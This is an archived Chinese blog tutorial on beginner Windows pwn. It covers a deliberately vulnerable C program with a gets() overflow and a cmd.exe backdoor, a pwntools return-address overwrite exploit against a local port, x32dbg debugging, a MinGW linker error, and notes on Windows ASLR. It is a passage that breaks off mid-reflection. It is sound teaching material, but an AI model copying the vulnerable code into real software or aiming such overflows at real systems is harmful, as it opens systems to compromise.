---
title: 教练 我也想入门windows pwn
author: ZIKH26
blog_name: ZIKH26's Blog
blog_url: https://zikh26.github.io/
source_url: https://zikh26.github.io/posts/f671ae0d.html
published_at: '2024-11-17'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- windows_pwn
summary: 前言这篇关于 Windows Pwn 入门的草稿应该是在 24 年初的时候写的，当时忘记因为什么原因搁置了。时间转眼已经到了 24 年底，这一年经历了挺多意料之外的事情，所以感觉时间过的飞快。今天整理了一下之前写的草稿，算是再水一篇博客。
  在 Linux 下的二进制漏洞利用已经较为熟悉的情况下，打算去了解一下 Wind...
license: 版权归原作者所有
content_hash: sha256:00147fab8d9984d0bce6e49691dc9fadc193f8e2a41d21071135ae47b4f1d01b
---

> **原文标题**：教练 我也想入门windows pwn
> **作者 / 博客**：ZIKH26（[ZIKH26's Blog](https://zikh26.github.io/)）
> **原文链接**：<https://zikh26.github.io/posts/f671ae0d.html>
> **发布日期**：2024-11-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

这篇关于 **Windows Pwn** 入门的草稿应该是在 24 年初的时候写的，当时忘记因为什么原因搁置了。时间转眼已经到了 24 年底，这一年经历了挺多意料之外的事情，所以感觉时间过的飞快。今天整理了一下之前写的草稿，算是再水一篇博客。

在 **Linux** 下的二进制漏洞利用已经较为熟悉的情况下，打算去了解一下 **Windows** 下的 **PWN** 。当时本意是希望在大三结束找实习时，可以对 **Windows** 平台的二进制方面漏洞利用有更多了解，但回过头来看，其实也没用上🥲。

## windows下的 ret2text

编写一份存在溢出漏洞和后门函数的代码，编译后进行分析、调试和利用，通过这个过程来对 `windows` 下的漏洞利用有一个基本认知

```c
//gcc -m32 test.c -o test
#include <stdio.h>
#include <stdlib.h>

void backdoor(void)
{
        puts("Congratulations!");
        system("C:\\Windows\\system32\\cmd.exe");
}

int main(void)
{
        char buf[0x10];
        puts("input >>");
        gets(buf);
        printf("data: %s\n", buf);
}
```

在 `github` 上有一个项目用来检测可执行文件（支持 `ELF` 和 `PE` ）的保护机制，在 [这里](https://github.com/Wenzel/checksec.py/releases/tag/v0.7.1) 可以直接下载 `checksec.exe` ，使用方法 `checksec.exe <file_or_directory>` 。用该工具检测下上面编译出来程序的安全属性

![image-20240309105757431](./images/01.webp)

在 `main` 函数的伪代码部分和源代码没有太大区别，而和 `Linux` 下明显不一样的地方是左侧的函数栏，出现了很多非自定义函数（去符号，没去符号的都有）。`Linux` 函数中虽然也有额外的函数但比 `windows` 下编译出来的少了很多。

![image-20240309104632628](./images/02.webp)

在漏洞利用的过程中，调试是极其重要的一环。调试大概又分成两种，分别从头开始调试程序和附加进程调试。后者在漏洞利用和验证时使用的更频繁一些，常常要配合 `python` 编写的攻击脚本在发送数据前后附加到进程上调试。

以编写上面代码的攻击脚本为例，进行附加进程调试的操作。

`gets` 读入数据到 `v4` ，其距离返回地址为 `0x10+0x4` 字节

![image-20240309110329592](./images/03.webp)

在垃圾数据后面填入后门函数的地址 `0x00401410`

![image-20240309110749504](./images/04.webp)

可以编写如下 `EXP` ，解释下这个 `remote` ，这里使用了 `Ex` 师傅编写的工具 [win_server](https://github.com/Ex-Origin/win_server) ，该工具可以将程序启动并映射在指定端口上。和部署 `pwn` 题类似，用 `nc` 或者 `pwntools` 中的 `remote` 函数可以和挂起的程序进行交互。

```py
from pwn import *
context.log_level = 'debug'
p = remote('127.0.0.1', 12345)
pause()
payload = b'a' * (0x10+0x4)
payload += p32(0x00401410)
p.sendline(payload)
p.interactive()
```

数据发送后发现没打通

![image-20240309195033732](./images/05.webp)

### 调试

我选择用 `x32dbg` 进行的调试，因为我在 `exp` 中发送 `payload` 之前使用了 `pause` 。此时目标进程也被阻塞了，所以第一步就是先运行 `exp` 并用 `pause` 卡住

![image-20240309195658678](./images/06.webp)

在 `x32dbg` 中选择附加

![image-20240309195720377](./images/07.webp)

搜索后确定 `test` 进程号为 `41380` ，点击附加

![image-20240309195804217](./images/08.webp)

加载到进程后，调试器界面如下

![image-20240309195858776](./images/09.webp)

最初我发现无论如何 `x32dbg` 也无法调试到 `test` 程序的代码段，加之该调试器刚开始用，不太熟悉。因此就用了一个比较笨的方法，去搜索程序中出现的字符串 `input >>` （后来知道 `ctrl+g` 可以直接跳转至指定地址处）

![image-20240309200524449](./images/10.webp)

经过过滤后可以查看到 `input >>` 字符串地址为 `0x40143F` ，双击进行跳转

![image-20240309200734233](./images/11.webp)

此时已经显示出了程序的代码段，去寻找一个合适的断点位置。

![image-20240309200818584](./images/12.webp)

我选择将断点下到 `printf("data: %s\n", v4)` 这行代码的 `call` 指令处，点击该地址，按 `F2` 当地址标红时，说明断点下成功了。

![image-20240309201026086](./images/13.webp)

此时要将 `exp` 的 `pause` 取消，`payload` 才能发送，不然进程还是会一直处于阻塞状态。当程序读取到输入后，会一直运行，直到遇见下的断点后停止。此时发现 `EIP` 寄存器已经变成了断点处的地址

![image-20240309201311166](./images/14.webp)

本次调试的目的是为了探究 `exp` 没有打通的原因，猜测是偏移量的计算可能出了问题。这个位置已经是 `gets` 读入了数据，那么应该关注寄存器和栈的状态。在红框的部分中分别标注了 `ebp` `esp` 寄存器的值以及栈区。`0x61616161` 是垃圾数据 `a` ，而 `ebp` 寄存器是 `0x0061FF28` ，在执行 `leave` 指令（相当于 `mov esp,ebp` `pop ebp` 两条指令）后，`esp` 会处于当前 `ebp` 下面一个内存单元的位置，并用 `ret` 指令跳转该内存单元中的地址。再观察栈区，发现 `ebp` 的位置并没有被垃圾数据所覆盖，而是在 `0x61FF24` 处就截止了。因此正确覆盖返回地址的偏移量应该在原本的基础上加 `8`

![image-20240309201739605](./images/15.webp)

修改 `exp` 后，再进行调试

```py
from pwn import *
context.log_level = 'debug'
p = remote('127.0.0.1', 12345)
pause()
payload = b'a' * (0x10+0x4+0x8)
payload += p32(0x00401410)
p.sendline(payload)
p.interactive()
```

此时可以看到 `main` 函数的返回地址已经被修改成 `0x401410`

![image-20240309203000473](./images/16.webp)

执行完 `ret` 指令后，执行流已经跳转到后门函数的起始地址 `0x401410`

![image-20240309203118990](./images/17.webp)

退出调试，让程序运行完毕，发现已经拿到了 `shell` 并且执行 `calc` 命令弹出了计算器。

![image-20240309203237597](./images/18.webp)

## 报错解决

### windows下gcc编译32位程序报错

在 `windows` 中编译 `32` 位的程序，会出现如下报错（编译 `64` 位的程序正常）。

```
PS C:\Users\86137\Desktop> gcc -m32 test.c -o test1.exe
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingw32.a when searching for -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmingw32.a when searching for -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingw32.a when searching for -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc.a when searching for -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0\libgcc.a when searching for -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc.a when searching for -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc_eh.a when searching for -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0\libgcc_eh.a when searching for -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc_eh.a when searching for -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmoldname.a when searching for -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmoldname.a when searching for -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmoldname.a when searching for -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingwex.a when searching for -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmingwex.a when searching for -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingwex.a when searching for -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmsvcrt.a when searching for -lmsvcrt
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmsvcrt.a when searching for -lmsvcrt
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmsvcrt.a when searching for -lmsvcrt
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmsvcrt
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libpthread.dll.a when searching for -lpthread
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libpthread.a when searching for -lpthread
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libpthread.a when searching for -lpthread
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libpthread.dll.a when searching for -lpthread
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libpthread.a when searching for -lpthread
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lpthread
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libadvapi32.a when searching for -ladvapi32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libadvapi32.a when searching for -ladvapi32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libadvapi32.a when searching for -ladvapi32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -ladvapi32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libshell32.a when searching for -lshell32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libshell32.a when searching for -lshell32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libshell32.a when searching for -lshell32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lshell32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libuser32.a when searching for -luser32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libuser32.a when searching for -luser32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libuser32.a when searching for -luser32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -luser32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libkernel32.a when searching for -lkernel32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libkernel32.a when searching for -lkernel32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libkernel32.a when searching for -lkernel32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lkernel32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libiconv.a when searching for -liconv
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libiconv.a when searching for -liconv
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libiconv.a when searching for -liconv
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -liconv
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingw32.a when searching for -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmingw32.a when searching for -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingw32.a when searching for -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmingw32
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc.a when searching for -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0\libgcc.a when searching for -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc.a when searching for -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lgcc
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc_eh.a when searching for -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0\libgcc_eh.a when searching for -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/libgcc_eh.a when searching for -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lgcc_eh
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmoldname.a when searching for -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmoldname.a when searching for -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmoldname.a when searching for -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmoldname
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingwex.a when searching for -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmingwex.a when searching for -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmingwex.a when searching for -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmingwex
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmsvcrt.a when searching for -lmsvcrt
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib\libmsvcrt.a when searching for -lmsvcrt
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: skipping incompatible D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/lib/libmsvcrt.a when searching for -lmsvcrt
D:/mingw64/bin/../lib/gcc/x86_64-w64-mingw32/8.1.0/../../../../x86_64-w64-mingw32/bin/ld.exe: cannot find -lmsvcrt
collect2.exe: error: ld returned 1 exit status
```

报错解决参考这篇 [文章](https://blog.csdn.net/chuanpeng0130/article/details/136382113) ，大概原因是我原本下载的是 `mingw64` ，在编译 `32` 位程序的时候就会出问题，重新到官网上下载一个 `mingw` ，然后修改下环境变量就行了

PS：后来又发现没办法 `64` 位程序了，索性又下载了一个 `mingw64` ，然后将两个路径都导入了环境变量，`32` 位的命名为 `gcc.exe` `64` 位的命名为 `gcc64.exe` ，这样就可以轻松切换两个 `gcc` 了。

## 关于 Windows 下的 ASLR 机制

### 起因：疑问的产生

关于 `Windows` 中 `ASLR` 的问题在我第一次做 `ret2dll` 的时候就注意到了，第一道 `ret2dll` 做的是这个 [题目](#root-me PE32 - Stack buffer overflow avancé) 。因为程序中没有 `system` 函数，需要去 `msvcrt.dll` 里获取。我用 `x32dbg` 看程序内存的时候发现 `system` 的地址一直没有改变，于是我就很纳闷，这泄露了个寂寞？当时我以为是 `ASLR` 没有开启，于是就放过了这里。而且那题是打的本地，第二次做 [ret2dll](#2024NKCTF_%E6%9D%A5%E7%AD%BE%E4%B8%AA%E5%88%B0) 时打了远程，我用格式化字符串泄露了远程的 `dll` 地址，发现还是固定的，不过因为 `checksec` 和 `x32dbg` 的插件 `checksec` 都没检测出来程序的 `ASLR` ，又放过了这个问题。

除去入门时自己写的例题 `ret2text` ，现在我做到了第三道题 [强网杯2020_easyoverflow](#%E5%BC%BA%E7%BD%91%E6%9D%AF2020_easyoverflow)。这道题看了师傅们的 `wp` ，要泄露 `StackCookie` 的值（这个没什么解释的，正常操作），接着要泄露程序基地址。刚开始我觉得也很正常，因为这个题开了 `ASLR` ，程序的基地址会随机化。可是我在之后的调试过程中，我突然发现程序的基地址似乎一直没有改变…

### 探索

起初我以为是 `x32dbg` 类似于 `GDB` 可以在调试程序时自动关闭进程的地址随机化，于是后来我先运行程序，而后附加进程调试，查看了程序基地址依然没有改变。而后我开始怀疑是不是程序的问题，我尝试自己去编写一个开启 `ASLR` 保护的程序

```c
#include<stdio.h>
#include<stdlib.h>
int main()
{
    char* heap = (char*)malloc(100);
    char stack[100];
    system("whoami");
    printf("Address of heap:0x%p\nAddress of stack 0x%p\nAddress of main 0x%p\nAddress of system 0x%p\n", heap, stack, main, &system);
    getchar();
}
```

刚开始直接用的 `gcc` ，但是 `ASLR` 一直开不起来

![image-20240325233320278](./images/19.webp)

导致程序的各类地址都是固定的

![image-20240325233216490](./images/20.webp)

后来测试的时候，发现在 `Visual Studio` 中编译的程序是开启了 `ASLR` 保护的

![image-20240325233716030](./images/21.webp)

再运行程序，查看打印的地址，发现只有堆地址和栈地址是随机的，而程序基地址（观察 `main` 函数）和 `dll` 模块加载地址（观察 `system` 库函数）依旧是固定值。

![image-20240325234108163](./images/22.webp)

此时我开始怀疑自己没搞明白 `windows` 下的 `ASLR` 机制到底是怎么一回事，然后经过漫长的搜索后，我发现了这些文章对我解决疑问很有帮助。

[ASLR · 探究底层机制：二进制安全 (crifan.com)](https://book.crifan.com/books/explore_underlying_mechanism_binary_security/website/windows/security_mechanism/alsr.html)

[ASLR in Windows | czxvan’s blog](https://czxvan.github.io/2023/10/22/Windwos-PWN/ASLR-in-Windows/)

[内存随机化保护(ASLR)简介 | Introspelliam](https://introspelliam.github.io/2017/07/14/0day/%E5%86%85%E5%AD%98%E9%9A%8F%E6%9C%BA%E5%8C%96%E4%BF%9D%E6%8A%A4-ASLR-%E7%AE%80%E4%BB%8B/)

[ASLR - What It Is, and What It Isn’t (morphisec.com)](https://blog.morphisec.com/aslr-what-it-is-and-what-it-isnt/)

经过阅读上面的四篇文章，结合自己上面的代码测试，能够让我有八成的把握坚信自己的想法是正确的–在 `windows` 中 `ASLR` 开启后只有堆、栈的区域是随机的，而程序基地址和模块基地址都是在重启系统时随机的，之后每次运行程序都是固定的。

但因为最开始做 `Linux` 下的 `pwn` 题比较多，`ASLR+PIE` 开满时，所有的地址在每次程序重新运行时都是随机的。相比较 `windows` 下的地址随机化，这让我一度不敢坚信自己的猜测。这意味着在本地分析程序时，我可以用调试器直接拿到程序或模块的基地址而无需泄露，甚至我可以花一段时间爆破出固定的地址，让随机化看起来形同虚设。

还有一个原因让我不确定，因为关于这个地址随机化的问题，之前看师傅们的文章中似乎并没有提及。

抱着请教的心态给 [Vergissmeinnicht](https://ret2ver.github.io/) 师傅发了一封邮件，在得到 **Vergissmeinnicht** 师傅肯定的答复后，我确定了上面的猜测（再次感谢 **Vergissmeinnicht** 师傅）

### 思考

后来我思索了一下，大概是这样的。

